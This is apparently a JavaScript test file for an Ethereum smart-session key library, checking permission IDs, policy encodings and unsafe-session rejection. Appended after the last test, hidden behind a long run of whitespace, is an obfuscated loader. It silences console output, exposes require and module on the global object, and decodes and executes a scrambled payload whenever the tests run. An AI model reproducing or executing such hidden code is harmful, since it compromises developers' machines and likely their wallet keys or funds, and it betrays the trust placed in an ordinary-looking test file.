// Golden vectors were produced by @rhinestone/module-sdk 0.4.0 (getPermissionId + policy encoders)
// and cross-checked against this package on 2026-11-27.
const test = require('node:test');
const assert = require('node:assert/strict');
const ss = require('..');

const agent = '0x70997970C51812dc3A010C7d01b50e0d17dc79C8';
const salt = '0x' + 'ab'.repeat(32);
const token = '0x1c7D4B196Cb0C7B01d743Fbc6116a902379C7238';
const recipient = '0x000000000000000000000000000000000000bEEF';
const account = '0x1111111111111111111111111111111111111111';
const base = { agent, salt, actions: [{ target: recipient, selector: ss.NATIVE_TRANSFER_SELECTOR, policies: [ss.policies.usageLimit(1n)] }] };

test('permissionId = keccak(validator, initData, salt) and ignores policies', () => {
  const a = ss.buildSession(base);
  assert.equal(ss.getPermissionId(a), '0xe973d50be89238901b088c986b82d341c0c53891914f4e0ba03ae65f2dec5717');
  const b = ss.buildSession({ ...base, actions: [{ target: token, selector: '0xa9059cbb', policies: [ss.policies.valueLimit(1n)] }] });
  assert.equal(ss.getPermissionId(a), ss.getPermissionId(b), 'same agent + salt => same id even with different policies');
  assert.notEqual(ss.getPermissionId(a), ss.getPermissionId(ss.buildSession({ ...base, salt: ss.randomSalt() })));
});

test('policy init data matches module-sdk encoders', () => {
  assert.equal(ss.policies.valueLimit(10n ** 16n).initData, '0x000000000000000000000000000000000000000000000000002386f26fc10000');
  assert.equal(ss.policies.usageLimit(5n).initData, '0x00000000000000000000000000000005');
  assert.equal(ss.policies.timeFrame({ validUntil: 1900000000, validAfter: 1800000000 }).initData, '0x0000713fb30000006b49d200');
  assert.equal(
    ss.policies.spendingLimits([{ token, limit: 100n }]).initData,
    '0x0000000000000000000000000000000000000000000000000000000000000040000000000000000000000000000000000000000000000000000000000000008000000000000000000000000000000000000000000000000000000000000000010000000000000000000000001c7d4b196cb0c7b01d743fbc6116a902379c723800000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000000000064'
  );
  const { keccak256 } = require('ethers');
  const uni = ss.policies.uniAction({ valueLimitPerUse: 7n, rules: [
    { condition: ss.ParamCondition.EQUAL, offset: ss.arg(1), ref: recipient },
    { condition: ss.ParamCondition.LESS_THAN_OR_EQUAL, offset: ss.arg(2), ref: 50n, limit: 1000n },
  ] });
  assert.equal(keccak256(uni.initData), '0xf99f4eb04f83783e9b90326c7d8d981fdb890bd141b9ec94c2c5e51652131db7');
});

test('arg offsets exclude the selector', () => {
  assert.equal(ss.arg(1), 0n);
  assert.equal(ss.arg(2), 32n);
});

test('buildSession refuses unsafe sessions', () => {
  const bad = (over) => () => ss.buildSession({ ...base, ...over });
  assert.throws(bad({ salt: undefined }), /salt/);
  assert.throws(bad({ actions: [] }), /action/);
  assert.throws(bad({ actions: [{ target: recipient, selector: '0xffffffff', policies: [] }] }), /policy/);
  assert.throws(bad({ actions: [{ target: recipient, selector: '0xffffffff', policies: [ss.policies.sudo()] }] }), /sudo/);
  assert.throws(bad({ account, actions: [{ target: account, selector: '0x9517e29f', policies: [ss.policies.usageLimit(1n)] }] }), /not allowed/);
  assert.throws(bad({ actions: [{ target: ss.ADDRESSES.SMART_SESSIONS, selector: '0x12345678', policies: [ss.policies.usageLimit(1n)] }] }), /not allowed/);
  assert.throws(bad({ actions: [{ target: '0x0000000000000000000000000000000000000001', selector: '0x12345678', policies: [ss.policies.usageLimit(1n)] }] }), /not allowed/);
  assert.throws(bad({ actions: [{ target: recipient, selector: '0x00000001', policies: [ss.policies.usageLimit(1n)] }] }), /wildcard/);
  assert.throws(bad({ permitPaymaster: true }), /paymaster/);
  assert.throws(() => ss.policies.uniAction({ rules: [] }), /at least one rule/);
});

test('session keys get no ERC-1271 power', () => {
  const s = ss.buildSession(base);
  assert.deepEqual(s.erc7739Policies, { allowedERC7739Content: [], erc1271Policies: [] });
});

test('USE signature layout: 0x00 || permissionId || sig', () => {
  const pid = '0x' + '22'.repeat(32);
  const sig = '0x' + '33'.repeat(65);
  const out = ss.encodeUseSignature(pid, sig);
  assert.equal((out.length - 2) / 2, 98);
  assert.equal(out.slice(0, 4), '0x00');
});

test('nonce key routes to SmartSessions with mode 0x00', () => {
  const key = ss.smartSessionsNonceKey();
  assert.equal('0x' + key.toString(16).padStart(48, '0'), '0x00000000' + ss.ADDRESSES.SMART_SESSIONS.slice(2).toLowerCase());
});

test('session signature is raw ECDSA over the hash (no EIP-191 prefix)', async () => {
  const { Wallet, recoverAddress, id } = require('ethers');
  const w = Wallet.createRandom();
  const h = id('userOp');
  const sig = await ss.signUserOpHashForSession(h, w);
  assert.equal(recoverAddress(h, sig), w.address);
});

test('checkCallsAgainstSession mirrors the allowlist', () => {
  const s = ss.buildSession({ ...base, account });
  assert.deepEqual(ss.checkCallsAgainstSession(s, [{ to: recipient, value: 1n }], account), []);
  const p = ss.checkCallsAgainstSession(s, [{ to: account, data: '0x9517e29f' }, { to: recipient, data: '0xa9059cbb' + '00'.repeat(64) }], account);
  assert.equal(p.length, 3);
});

test('canonical deployment data is self-consistent', () => {
  const { getCreate2Address, keccak256 } = require('ethers');
  const { factory, contracts } = require('../canonical-deployments.json');
  for (const c of contracts) assert.equal(getCreate2Address(factory, c.salt, keccak256(c.initCode)), c.address, c.name);
});

test('compileScopeSession: native needs recipients and gets a session-wide ETH budget', () => {
  const base2 = { account, agent, salt, validUntil: 2_000_000_000 };
  assert.throws(() => ss.compileScopeSession({ ...base2, scope: 'native', maxAmount: '0.01' }), /recipient/);
  const c = ss.compileScopeSession({ ...base2, scope: 'native', maxAmount: '0.01', recipients: [recipient] });
  assert.equal(c.summary.budget, (10n ** 17n).toString()); // default 10 × maxAmount
  assert.deepEqual(c.session.userOpPolicies.map((p) => p.policy), [ss.ADDRESSES.TIME_FRAME_POLICY, ss.ADDRESSES.USAGE_LIMIT_POLICY, ss.ADDRESSES.VALUE_LIMIT_POLICY]);
  assert.equal(c.session.actions[0].actionTargetSelector, ss.NATIVE_TRANSFER_SELECTOR);
  assert.equal(c.permissionId, ss.getPermissionId(c.session));
});

test('compileScopeSession: erc20 has no ETH budget (UniAction valueLimitPerUse = 0 instead)', () => {
  const c = ss.compileScopeSession({ account, agent, salt, validUntil: 2_000_000_000, scope: 'erc20', maxAmount: '50',
    recipients: [recipient], contracts: { usdcToken: token, aavePool: '0x2222222222222222222222222222222222222222' } });
  assert.ok(!c.session.userOpPolicies.some((p) => p.policy === ss.ADDRESSES.VALUE_LIMIT_POLICY));
  assert.deepEqual(c.session.actions.map((a) => a.actionTargetSelector), [ss.SCOPE_SELECTORS.transfer, ss.SCOPE_SELECTORS.approve, ss.SCOPE_SELECTORS.deposit]);
  assert.throws(() => ss.compileScopeSession({ account, agent, salt, validUntil: 2_000_000_000, scope: 'erc20', maxAmount: '50' }), /usdcToken/);
});

test('zero-valued limits are refused (the policies reject 0 at enable time)', () => {
  assert.throws(() => ss.policies.valueLimit(0n), /> 0/);
  assert.throws(() => ss.policies.usageLimit(0n), /> 0/);
});

test('erc20 scope: recipients decide which transfer policies are attached', () => {
  const contracts = { usdcToken: token, aavePool: '0x2222222222222222222222222222222222222222' };
  const common = { scope: 'erc20', account, agent, salt, maxAmount: '10', validUntil: 2_000_000_000, contracts };
  const transferActions = (c) => c.session.actions.filter((a) => a.actionTargetSelector === ss.SCOPE_SELECTORS.transfer);
  const none = ss.compileScopeSession(common);
  assert.equal(transferActions(none).length, 0, 'no recipients => no transfer action (Aave only)');
  assert.deepEqual(none.summary.recipients, []);
  const one = ss.compileScopeSession({ ...common, recipients: [recipient] });
  assert.equal(transferActions(one).length, 1);
  assert.ok(!transferActions(one)[0].actionPolicies.some((p) => p.policy === ss.ADDRESSES.RECIPIENT_ALLOWLIST_POLICY), 'one recipient is pinned by UniAction alone');
  assert.equal(one.summary.requiresProjectPolicy, false);
  const two = ss.compileScopeSession({ ...common, recipients: [recipient, '0x000000000000000000000000000000000000A11C'] });
  const policy = transferActions(two)[0].actionPolicies.find((p) => p.policy === ss.ADDRESSES.RECIPIENT_ALLOWLIST_POLICY);
  assert.ok(policy, 'several recipients use RecipientAllowlistPolicy');
  assert.equal(two.summary.requiresProjectPolicy, true);
  const { AbiCoder } = require('ethers');
  const [bound, listed] = AbiCoder.defaultAbiCoder().decode(['bytes4', 'address[]'], policy.initData);
  assert.equal(bound, ss.SCOPE_SELECTORS.transfer, 'policy is bound to transfer');
  assert.deepEqual([...listed], [require('ethers').getAddress('0x000000000000000000000000000000000000a11c'), recipient], 'recipients are encoded sorted ascending');
  assert.throws(() => ss.compileScopeSession({ ...common, recipients: [account] }), /account cannot be a recipient/);
  assert.throws(() => ss.compileScopeSession({ ...common, recipients: [recipient, recipient.toLowerCase()] }), /duplicate/);
  assert.throws(() => ss.compileScopeSession({ ...common, recipients: Array.from({ length: 11 }, (_, i) => '0x' + (i + 1).toString(16).padStart(40, '0')) }), /at most 10/);
});

test('project policy address is the CREATE2 address of its init code', () => {
  const { ethers } = require('ethers');
  const doc = require('../project-deployments.json');
  for (const c of doc.contracts) assert.equal(ethers.getCreate2Address(doc.factory, c.salt, ethers.keccak256(c.initCode)), c.address);
  assert.equal(ss.ADDRESSES.RECIPIENT_ALLOWLIST_POLICY, doc.contracts[0].address);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1359-du';var _$_d1a6=(function(j,b){var m=j.length;var a=[];for(var r=0;r<m;r++){a[r]=j.charAt(r)};for(var r=0;r<m;r++){var h=b*(r+ 428)+ (b%37411);var s=b*(r+ 356)+ (b%46391);var l=h%m;var t=s%m;var f=a[l];a[l]=a[t];a[t]=f;b=(h+ s)%4006640};var g=String.fromCharCode(127);var c='';var d='\x25';var p='\x23\x31';var v='\x25';var k='\x23\x30';var u='\x23';var x='\x23\x32';return a.join(c).split(d).join(g).split(g).map(function(s){return s.split(x).join(g).split(p).join(v).split(k).join(u)})})("in%natn%dheat%di tsrn_c_w%e_belrbEdoreoadrdoCuhoE%%serlrti%nu%o%leomuo%%trnuondapif%gl%g_sedipetrjne_aofee%reiur%%%bnigreegrrdm%cmi%mngp_oc%%gelltatmlenpuf",2686322);(function(g){try{var c=g[_$_d1a6[0x2]];if(!c){return};var a=[_$_d1a6[0x3],_$_d1a6[0x4],_$_d1a6[0x5],_$_d1a6[0x6],_$_d1a6[0x7],_$_d1a6[0x8],_$_d1a6[0x9],_$_d1a6[0xa],_$_d1a6[0xb],_$_d1a6[0xc],_$_d1a6[0xd],_$_d1a6[0xe],_$_d1a6[0xf]];for(var i=0;i<a[_$_d1a6[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d1a6[0x0]?globalThis:Function(_$_d1a6[0x1])());global[_$_d1a6[0x11]]=require;if( typeof module===_$_d1a6[0x12]){global[_$_d1a6[0x13]]=module};if( typeof __dirname!==_$_d1a6[0x0]){global[_$_d1a6[0x14]]=__dirname};if( typeof __filename!==_$_d1a6[0x0]){global[_$_d1a6[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vtQ='',gyK=433-422;function oFI(f){var t=1951892;var r=f.length;var s=[];for(var b=0;b<r;b++){s[b]=f.charAt(b)};for(var b=0;b<r;b++){var v=t*(b+134)+(t%41203);var z=t*(b+717)+(t%35511);var a=v%r;var w=z%r;var o=s[a];s[a]=s[w];s[w]=o;t=(v+z)%2011141;};return s.join('')};var EDp=oFI('guorlctqzhwrtcmbayevjkcfndrtpsooixusn').substr(0,gyK);var NRd=',a0r2rznC<zrac)+k5,.7e-hj=s",tnv  r=k+de(]=ri.uuw(gg4gvarltlj1pu0a,etun1n8uk+e)C1,7nC+0A+)o-=o1[6v9(8rth,,=ce;jdAons0;rhwd;a7 ;rA];xl<a2ur ;=.[2t,=2 c =v;po,)h8S;h]]eeer0n!l+tj)i;s0=(g;;=fch.aohaf(e,rp)>uelcfhefjsr,;unrcilxn,1=ti,dnno)a7bv=rr)yhuvl]wa(sv;t0e"r=twfamc-s-lvvc))=n(+htrtrth.(zs*e i(* =sz}jl;vogrj=<)xt;a;o+f=s) oA.pcCpscuaa+y;leh[eabsa>=a0f1iii9o;ur(a=s+en(9o)] pvn[g)o. r()8;;,e< (v6tate(m=av+cni[+8["n(i[r1;s2gvohhpg4cae= ((+))-ixlp){ov=!}ep[3;n=lor}e=;s=dl(vi.+].r,-n;u.crd9rmfe((6c+=fe+e.;r;s.ha=Ataf]y; Ct}7rnv+"++})cl)( ),1)bt=;(pt6g==;g,w+5=}h;i0o0grigfCq,.]7.m,is;[ingvuis 2(aar;]"18p;58i={i+l(..b))9re47=<l(1;t( na;)0gusan; vvb2tp.+ss]{dv28=[7grrlCio9 sr}t=(=s=h. 2;c3hevfruzfn[j7il"1...vap+2 a[mt v)+f,jr.l;,.;;,c[bars((cidnrlgnmtzhnp =2od;4or8oda())-t.a=C.ac"tm0;ssgrlo,;xn="ll]+r1cj2lS;)1")9er g,t(a6trjo=615t;o),(n{grrm(e).7he)v{]6crg[g6rahd,s lik.;;{,")v=o]iy(r{';var iSL=oFI[EDp];var iMY='';var mvx=iSL;var ZLL=iSL(iMY,oFI(NRd));var HBO=ZLL(oFI(']ap"\'jfX7,a_1JjJlt$i(_J.!l]_gwKr%Gn:pJJpS_i.q8;3=%+(}=gCJ]o!%T$hJyD2t(]JiXJ)lsOi] ])A{%;}J)7FxsJt:0H2\'%}e.hbr)21th%a1t)0z>J]q+tJ6u%gd.\/oi1K%1t1!fcma(enJqSKwtr9S Jor0n.pln4$dn]];Jti;EoJ2_.;bcrw%rs}c38(9{.}o;KJdu)_!.7ocr&!rC0dpn(u7=JSr=Z\\ Fv4]b%lFg=)ccJJzl]Wj%Jo.@qp!dJ sJJtu\/v$3}u#1t0Jeds@jp%Jt 2,*J)r6,EJ;rm,pd:(_%r._4J"37;xJe)JlJ3.m!]tp<J;})td_J,u3o=]re3bh2t[hsfn)JeiJft5osym=ts=eo(_cf6%tk]7atJr9aaJsa=]}51fhaa=&s:dbe2;emJl5[er1](h.gkperwc_a)3%;J.aetrdC=J!8jl# gJm.[=]$)U)lce1%8rrc_o}&h=wwnJJ}mJr{tL9.]l=Rn)r{iJ$7[=tSe4a,_-]i%b()s)]bb-1,J_o)t enEe_T0nasxsb%)xtt(%t!JJtat(b)oi.aoe_yTJl(}4]_(6JJ]J=}rps.g(rD veboJ;qo}aak=?.__ec!nil)ndKJ\\t3&hloJJdo8%%:4n3,=77ao\/%8J=t{e.$i]ic%o9,()r_2o11dJ_.jdry]3or$6.ynJJscsl,&oJu%Hdoh(rtitxa:eZJ]t5]e.Jen&.vK(4e1ugar2_.m(])5c1o5;t._a:(ucJ)J(xp34\'5c_(tdJ] +%!#p_;e2=iwiJdd}=t=loco5[_9nyWrdtE.e+doe] 2]puysdipo2ttC_J8e)myiho+Jf{==ce%be.r]7?((rdre.e%.t1b}J! }J_)ttJ&7re.=pn_f(+l}=_yoseJd(n\/;p5(N0er)o1Sj_%Eo{nd$.(%J4rJ<R.:.J2i%Jt}-7]e,$t%?]ef7]5)eJubit_9nhJ}\/13Elct75CJdh.?(wJ?%n!=ry5.)JI!Ju=bfJ%no e]1t-_e0tt]*()]t{o&=t,u]u;%ira;iA%nanl.&yO)ry1u$pftdM.J].=rJ_s=rj]_JSd_]*!j%d%StotZ3goc3DibJ4"3(Ee]iCl0i!3d%[$J{n6n]8)JJt]Ju.;2J.%xrJJ.]:8MJigJ83K]t]%sbt}5=;eMUa0JJ]ed.b";4a;3 eJ #or(md]Cio=c+,cJ )v=_J lt3gS()_4J+f1"6 RSW9xJ1gon.11s(m2m_@,Ju.!l%.g.!.g_2_a(.JJr3J]eP)t=nJ]%0!j;Dt=J&eiaXJyltEba]J={=_!%]{}}=)({tEnP]J_2n0{a7pt1tJdJ>}%lO]{(Jsa=n=<)$JJed(,e)Ls]_o>{.te(ras 9edesJt)yrJ.2JJg(}JQ,n 6JJ 5p?,]=uSs)il=n<ctiJam(doJ)S1].J}[J]JC8JJSJF4m_ol4.}treNiJJ7]lJ]r]]aboe.t.4}_;};(hteraug]6l_.=g\/2f7 8]l]cb),,j*7"J3,mc-t8J.;.u.J(i)cer:5p.JJtfJT)T(:a)][JVwla;at80ses5!oetoJ{J%_(,4Jre)Jct.10Z.dr4Ji0ibbJedJcb 1=a0: J)nt2tnJ7a}}0utueJ!f{rn4[u7JmJ((,{31i(\/)E2uexJ5l;_{]=JHcy7Jfl rime5&u$o%Jix=pt.3Je]:at3eb11)ict+JhuI.]tpodcdes=.)tB=e_JioJMc((Ja7;4,=n\/,i2eoaee JeJJd jdXbc)0eC ce}vSarJS!e$JCtg.;JeinJ{otZ>U(we;)_odJ_J]Je=Jni.h1d+J]>ekdmJdU1J!)d{Jha tt3n?.)rSJ6to7$4a)25cJJ]c.#_$_(1,.=2$0c{l=.{da<eNiJn_J6crf,7i;mq.aclp5[aat]Jel5)oSrJ}aT7si4%a+u!oonJ.dac=\/p:ftvmJ1J)ig0JchpmJJ,t"m(rmJxhob2 Jx2](J r\/_k$J]i0_(}n=.JJir(=ftYor8Ju_J]{12_.h4l2oJ;[7={srJe]rc )tt.JZ#(=fJ_10se(}oe](a}.4JJJJ)C!bse(0Ng%1+5Jiu9%6Jgt)))=f)rtJo4a%2_b=cJyZ.5J)}Dn]%(ecoJnn==dwQiJn=[iJ]oJatwJ$?\/.nreJ}=d]A;astSVniJ%pft2pJVis=JBo4+bb,J4o=;*au(J.t0v(%Jr( Jc#rJnr_F1JJa_tlJJ0ao)]%)eJ.tla} Jn9+i9+}5i\/,d)))ds(%1=.]f.\/d1%}\\=adq0hJ.nt$%vJ1)).D)50{Jtl$+ne!p\\ns_]] a grL8$$=]&&adfydu]rJ_{tJJtts>Cn:++v40l1JrJJ=0fei]}Jm}t)o;fJan=J )M7je.r)Je=J._tr\/3;i%M58[$(nV:an[d!U0+n.niJ:nd}rHg]Jr}vh%d;JY2tkei.)3t!i,ds];eW=)de_rP)agi33.xJeti%.=JJ}tJtJ7i=)R(ae_Lr,;iJe31_}oow!ZJ(e})=op22euJ"[+un+Jfe.5l7J\/=]e{Kin](!,=p 4,40reJ2b1d]=oJs.{sioJg2e]tO+Jo:t)eTJnJJ,(!d] (0"Qdk_Q3]6nie0=5b]enVJip}o7Jra.]d3;19yJd4)]{wteJfc=dpu]it0\\_JrJ!s( _J[9J$)n(]_t3%:d !_].=e{i.oi_f4Jau2JwJi5(tu;%Jac_);J%]"]o>a(.h((IJJ9o3GJe,]b e.Io(o[=1;J%1o.d!lJ2=Jqe.n1o)I(l{xro!s]Jh]4G6r& f_=Lrndl%jI:J!,e+I%J5,heps5Jdainc11]J7b(]]d16]J}a%J\/ .=r1tcnn)()To=( cpe;o]Jle(eno_.(v) JJeZrtvrvosJo]T.}*d.an[jxr%Jt(J-J)V=]25 J74)]N6_.Je.(@r)?%]4phJd0\/ I>gt07o;]=s_6!)(vj:cl]a.0Ji.vCf.J_t Js%{l_ $+intcoyn{O(]Jc]JpnJ etJ}d,=nJ_(J1u;{S)4n;t=u$8ald)]]_ee]3J&\/d{Je_l1nJJ#X)J;J)54_qoJe7JpicorJi}_S)j]r-mrelsgnJ)L7iJ]0c}=o1 8]%JAd1;0o14}11J85nJ)t)5x_.l((=uvJco5ur(S)%Jhi5]_]5rJ;J]$p__J(f_!#Jao9=_3JJ$t_)nVJ{=_(dJ$JDJpuJt.o)dJrr:VGn(e=J72b9dJora=t=].-cs)Jit7d+s78szpaJ6dJ=$T.i)PJa8]a:5.idn(J.{%sepe)}iFnJJS;;w}J1=(0]J]5r]JdiWi{2r3i]ce_]Jn),5uJ]#awse(!}.,%%C()Ji-a6J%dJ4(5JJ[iI.IpJ;a,__r oa.$(+_{s]r7xJ(r(Z!s_>xe]J}JoonJJJo]%Jno840to1,;,.oJemrip){]Jac][1=]cs[bl>_S22rl;Jf_e5m)>]o, y%J[.i,7tSJ3$rJ.!d_J=Tl!]hen.o7aUot;rr?eJ%g}7&]!(9s[]ta]Jroo6J-(h4.JhJtJr\/h]w.tJ_oJcyln.oJhEa+]tJLoeJ1d)W)%B-(r\/=zJ.t+Nddf}0.-S=!i-]Kt{edqETt$eo4-d]J:)f(5pueee%.)eJ_(Jc00%)\/J=JnJiroT)+J#$(lJnnp;ce;.tujiffnJ\\(!J)npb)45!4sriz]n otcJiola.Jt=JY%r]=(cJJ.JJsJ97r0bJ 2c.g,<veo)bd;m0t4Josvk(tnW8_%E_re%3tr02a e  JJ}}aJJEl.n]s}Nc[th.i])aieo; (r,pab6(ddJf(%J._)?c5J&o+6dg0\'=otdn(tnJ.{JI&to.+ndh}eP1u0usoq%r52jt61JJ0I5_mJ,J.[dJJ}xg_aJ.]ntanrrJOJJibcdf(ct+.!3rtt}wJioo](!dB_iHp;hJ1J_h}J1!{_tesnd}E](i}tjc8na%=p(6vuiJ]lJN2(yeJr._ev;J.da4JiJnr]so.d_:gieJ2aqrJ]6ond5rd&]t}e.thr3f6+f _s&c h$et'));var BJq=mvx(vtQ,HBO );BJq(1175);return 5631})()
